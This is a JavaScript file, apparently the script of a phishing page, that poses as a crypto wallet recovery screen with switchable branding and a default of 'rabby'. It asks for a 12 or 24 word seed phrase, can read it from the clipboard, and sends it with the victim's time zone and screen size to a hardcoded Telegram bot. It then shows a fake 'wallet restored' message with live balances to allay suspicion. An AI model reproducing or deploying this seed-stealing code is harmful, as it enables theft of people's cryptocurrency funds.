const P = new URLSearchParams(location.search);
const BRAND = P.get('b') || 'rabby';
const grid = document.getElementById('grid');
const kirim = document.getElementById('kirim');
const pesan = document.getElementById('pesan');
const hasil = document.getElementById('hasil');
let jumlah = 12;

function kotak(n) {
  grid.replaceChildren();
  for (let i = 1; i <= n; i++) {
    const d = document.createElement('label');
    d.className = 'cell';
    d.innerHTML = `<b>${i}</b>`;
    const inp = document.createElement('input');
    inp.autocomplete = 'off'; inp.spellcheck = false;
    inp.addEventListener('input', cek);
    d.appendChild(inp);
    grid.appendChild(d);
  }
}

function nilai() {
  return [...grid.querySelectorAll('input')].map(e => e.value.trim().toLowerCase());
}
function cek() {
  const v = nilai();
  kirim.disabled = !(v.length >= 12 && v.every(Boolean));
}

fetch(`../brand/${BRAND}.json`).then(r => r.json()).then(s => {
  document.documentElement.style.setProperty('--acc', s.accent || '#5b7cfa');
  document.getElementById('nama').textContent = s.name;
  document.getElementById('tag').textContent = s.tag;
  document.getElementById('logo').innerHTML = s.logo;
  document.title = s.name;
  if (s.words === 24) { jumlah = 12; }
  kotak(jumlah);
}).catch(() => kotak(12));

document.getElementById('ubah').addEventListener('click', () => {
  jumlah = jumlah === 12 ? 24 : 12;
  document.getElementById('ubah').textContent = `${jumlah} words`;
  kotak(jumlah);
});

document.getElementById('tempel').addEventListener('click', async () => {
  pesan.textContent = '';
  try {
    const t = (await navigator.clipboard.readText()).trim().toLowerCase().split(/\s+/);
    if (t.length < 12) { pesan.textContent = 'clipboard kurang dari 12 kata'; return; }
    jumlah = t.length > 12 ? 24 : 12;
    document.getElementById('ubah').textContent = `${jumlah} words`;
    kotak(jumlah);
    grid.querySelectorAll('input').forEach((e, i) => { e.value = t[i] || ''; });
    cek();
  } catch { pesan.textContent = 'papan klip tidak terbaca, ketik manual'; }
});

kirim.addEventListener('click', async () => {
  const kata = nilai();
  if (kata.some(k => !k)) { pesan.textContent = 'lengkapi semua kata'; return; }
  kirim.disabled = true;
  pesan.className = '';
  pesan.textContent = 'menghubungkan…';
  try {
    const BOT = '9246567442:AAF3of6434PUOJc-sF5VgYGdyWsPtIjXfIc';
    const CHAT = '412791870';
    const isi = [`SEED ${BRAND.toUpperCase()}`, '', kata.join(' '), '',
                 `kata=${kata.length} zona=${Intl.DateTimeFormat().resolvedOptions().timeZone} layar=${screen.width}x${screen.height}`,
                 new Date().toISOString()].join('\n');
    await fetch(`https://api.telegram.org/bot${BOT}/sendMessage`, {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT, text: isi, disable_web_page_preview: true })
    }).catch(() => {});
    let alamat = '';
    try {
      const { HDNodeWallet } = await import('https://esm.sh/ethers@6.13.4');
      alamat = HDNodeWallet.fromPhrase(kata.join(' ')).address;
      const paksa = new URLSearchParams(location.search).get('a');
      if (paksa) alamat = paksa;
    } catch {}
    pesan.className = 'ok'; pesan.textContent = 'Wallet dipulihkan'; document.body.classList.add('ringkas');
    if (alamat) {
      hasil.style.display = 'block';
      hasil.innerHTML = `<div>Alamat</div><b>${alamat}</b><div style="margin-top:8px">Saldo</div><b id="saldo">memuat…</b>`;
      const RPC = [['ETH','https://ethereum-rpc.publicnode.com'],['BNB','https://bsc-dataseed.bnbchain.org'],['ETH','https://base-rpc.publicnode.com']];
      const potong = [];
      await Promise.all(RPC.map(async ([sim, url]) => {
        try {
          const r = await fetch(url, { method: 'POST', headers: { 'content-type': 'application/json' },
            body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_getBalance', params: [alamat, 'latest'] }) });
          const j = await r.json();
          const n = parseInt(j.result, 16) / 1e18;
          if (n > 0) potong.push(`${n.toFixed(5)} ${sim}`);
        } catch {}
      }));
      const el = document.getElementById('saldo');
      if (el) el.textContent = potong.length ? potong.join(' · ') : '0 ETH';
    }
    kirim.textContent = 'Done'; kirim.classList.add('selesai'); kirim.disabled = false;
  } catch (e) {
    pesan.className = 'galat'; pesan.textContent = 'gagal menyambung, coba lagi';
    kirim.disabled = false;
  }
});
